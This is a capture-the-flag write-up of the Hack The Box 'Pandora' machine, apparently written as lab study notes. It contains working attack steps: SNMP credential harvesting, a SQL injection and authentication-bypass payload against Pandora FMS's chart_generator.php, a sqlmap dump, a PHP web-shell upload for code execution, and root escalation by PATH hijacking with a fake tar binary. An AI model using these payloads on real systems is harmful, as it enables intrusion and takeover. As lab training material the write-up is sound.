# HTB Pandora

IP: 10.129.158.135

nmap: 

```
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 24:c2:95:a5:c3:0b:3f:f3:17:3c:68:d7:af:2b:53:38 (RSA)
|   256 b1:41:77:99:46:9a:6c:5d:d2:98:2f:c0:32:9a:ce:03 (ECDSA)
|_  256 e7:36:43:3b:a9:47:8a:19:01:58:b2:bc:89:f6:51:08 (ED25519)
80/tcp open  http    syn-ack ttl 63 Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Play | Landing
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

# Website

![](<images/Pasted image 20261224140731.png>)

main website is a fairly simple and doesnt have much for us, scanning the page we can actually find the domain of panda.htb we can add that you our /etc/hosts and start fuzzing for directories and subdomains

both fuzzing come back empty

![](<images/Pasted image 20261224141200.png>)

![](<images/Pasted image 20261224141209.png>)

while I scan the source code of the website I will kick of a nmap UDP scan, UDP scans usually take a while but I wanted to speed this up since I didnt want to sit here for over an hour waiting for it finish, we can run the following command

```bash
nmap --max-retries 0 -sU 10.129.158.135
```

it will generate a lot of wrong ports but it was able to get the open port as well

```
Warning: 10.129.158.135 giving up on port because retransmission cap hit (0).
Nmap scan report for panda.htb (10.129.158.135)
Host is up (0.022s latency).
Not shown: 991 open|filtered udp ports (no-response)
PORT      STATE  SERVICE
161/udp   open   snmp
764/udp   closed omserv
6001/udp  closed X11:1
18258/udp closed unknown
40116/udp closed unknown
43195/udp closed unknown
49161/udp closed unknown
49262/udp closed unknown
64590/udp closed unknown
```

now that we know SNMP is open we can run a more targetted scan towards it


```
nmap -sV -p 161 -sU 10.129.158.135
```

```
PORT    STATE SERVICE VERSION
161/udp open  snmp    SNMPv1 server; net-snmp SNMPv3 server (public)
Service Info: Host: pandora
```

SNMP is a cool service to enumerate and learn about, we first want to find the community string so we can use snmpwalk and enumerate the service, we can use hydra to find this community string, 90% of the time it will be 'public', but I've had experience were the public string only gets us so much and we have to enumerate for a second string using tools like SNMP-brute that will give us access to more

![](<images/Pasted image 20261224143402.png>)

with the public string we can find our target user: daniel

![](<images/Pasted image 20261224143810.png>)

we can keep scanning to check if his creds are in plane text somewhere in the long output or we can use SNMP-brute to see if we can find more community strings. after scanning the output we do find them

![](<images/Pasted image 20261224144128.png>)


```
daniel:HotelBabylon23
```

since we dont have a login page on the web we can try the credentials over SSH and see if we log in as the user.

![](<images/Pasted image 20261224144300.png>)

we dont get the flag yet but we do see that we got a second user 'Matt', so we attempt to move laterally to him, doing some enumeration we can find there is a Pandora FMS website running internally, this web is running a postgress DB but no creds yet, but we can use SSH to portward the web and access it from our machine. something very interesting that I didnt know what it looked like happens here, I knew that one single port running apache in this case could run in multiple network interfaces, but at first when I was doing this box, I didn't know that it would show up in ss as:

```
'*:80' 
```


we can confirm that the there is in fact another website running on localhost by looking at the sites-enabled config of apache2

![](<images/Pasted image 20261224151714.png>)

we can access the internal web and enumerate it to look for vulnerabilities

![](<images/Pasted image 20261224152110.png>)

the web actually exposes the version of pandora FMS running and we can do research for any vulnerabilities that exist in this version

we can find two interesting one:


![](<images/Pasted image 20261224152306.png>)

we can try daniels credentials see if we get acces to the web, if not we will need to exploit the sql injection first

![](<images/Pasted image 20261224152422.png>)

looks like daniel can only use the API, we can look at it but I much prefer to run the sql exploit see if we can leak matt's credentials, the SQL injection vulnerability is the following endpoit


```
/pandora_console/include/chart_generator.php
```

we can use the following payload to force a SQL error to leak


```
GET /pandora_console/include/chart_generator.php?session_id=1'
```


![](<images/Pasted image 20261224154954.png>)



after doing some research we can use the same payload along with a SQL UNION injection to bypass the authentication and access the website, we can also feed all of that information to sqlmap and see if the script can find more stuff for us to use.

payload:

```
/pandora_console/include/chart_generator.php?session_id=%27%20UNION%20SELECT%201,2,%27id_usuario|s:5:"admin";%27--%20-
```

using sqlmap we can dump tht users database and find Matt's hash

![](<images/Pasted image 20261224160441.png>)

unfortunately it cannot be cracked so we move back to the Authentication Bypass

![](<images/Pasted image 20261224160706.png>)

now that we have auth access to the website we can move to the check if the authenticated RCE is present and we can take advantage of it. reading from the cve search it looks like that using the admin tools we are allowed to upload any php file we want, Im not sure how sanitized this is, so we can test it by uploading a cmd.php and see if we can commands execution.

after a lot of testing I found that google is wrong, the rce is not in the file repository manager, instead we have to navigate to the normal file manager under admin tools

![](<images/Pasted image 20261224163236.png>)


in there we have to upload our php file and get the address of it for us to execute it, my address was teh following.

```
pandora_console/include/get_file.php?file=L3BhbmRvcmFfY29uc29sZS9pbWFnZXMvY21kLnBocA%3D%3D&hash=aee31e093a2791151f5627c78386eb60
```

the file is going to url encoded and base64 encoded as well we need to decode it fully to get the full path, I used Burps decoder to accomplish this

![](<images/Pasted image 20261224163532.png>)

now that we have the path we can easily navigate to it and execute our code

![](<images/Pasted image 20261224163649.png>)

I had previously already uploaded my shell along side the cmd payload so all I had to do was switch cmd.php to shell.php and we get as shell as matt

![](<images/Pasted image 20261224163829.png>)

this is more preferance but I upgraded my shell to a ssh connection to go for privesc

# Privesc

doing some enumeration for privesc we can actually see how SNMP leaked daniels credentials

![](<images/Pasted image 20261224164307.png>)

root runs a script with daniels credentials written on the command and since snmp lists all of the process running on the box those credentials are reflected on the snmpwalk output.

we can run linpeas to help us enumerate the path forward and it actually find something interesting, mat has read and execute rights that we migth be able to leverage

![](<images/Pasted image 20261224165221.png>)

we might be able to exploit a setuid exploit to gain access to root, weirdly strings is not present on the box so we cant attempt to read the readable text inside the binary to get a grasp of what it those but we do have execute rights so, we can just run it and we see that all it does is , it backs up everything under /var/www/pandora.

doing some more research about the exploit it looks like we have to do path injection which is something I've never done before but from watching videos and doing research I think I got a pretty good grasp of what I need to do.

the set up is actually far simpler than I thought, after watching some videos about the box and seeing the binary on ghidra we can see what the binary is doing

![](<images/Pasted image 20261224170720.png>)

from the video's I've watched to understand this better the vulnerable line of this code is this one:

```
iVar1 = system("tar -cvf /root/.backup/pandora-backup.tar.gz /var/www/pandora/pandora_console/*");
```

now why is it vulnerable as far as I understand it, its because its executing tar without calling its full path, if the code was this:

```
iVar1 = system("/bin/tar -cvf /root/.backup/pandora-backup.tar.gz /var/www/pandora/pandora_console/*")
```

calling the literal path of tar then it would not be exploitable to path injection.

now how do we set up the path injection, simple.

step 1: we create a fake tar file in a directory we control and we echo /bin/bash into it.

```
echo /bin/bash > tar
```

I did it in the matt's home directory just to be safe but in theory any directory you control works

step 2: we want to grab the path of that new tar file and add it to our environment path, nomally our $PATH looks like this:

```
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/snap/bin
```

what the PATH does is whenever we run a binary lets say nmap, if we execute nmap alone without specifying the literal location of the nmap binary, linux checks every section of your environment path and looks for the name of the binary we are executing and then executes it, that look up happens left to right so in the path above, it starts at /usr/local/sbin and ends on /snap/bin, and it stops when it finds the name of the binary we execute.

how path injection works, we export the path we want at the very beginning so the look up starts with the directory we control.

```bash
export PATH=/home/matt:$PATH
```

now here is the important part, we need to add the :$PATH at the end so our path appends to the already current path, if we do it without it, it overwrites the entire path and we are essentially doomed because we cant run anyhing. that being said once we export it this is what it will look like

![](<images/Pasted image 20261224172343.png>)

see how now it starts with our controlled directory. what that its doing now, since the tar command used in the pandora_backup binary doesn't have the literal path to tar, it will start the look up from left to right and see that 'tar' is in /home/matt and blindly trust that its the actual tar binary. so now all we do is give our fake tar execute rights

```
chmod +x tar
```

and run /usr/bin/pandora_backup, when its done running we will get roots uid and control root

![](<images/Pasted image 20261224172746.png>)
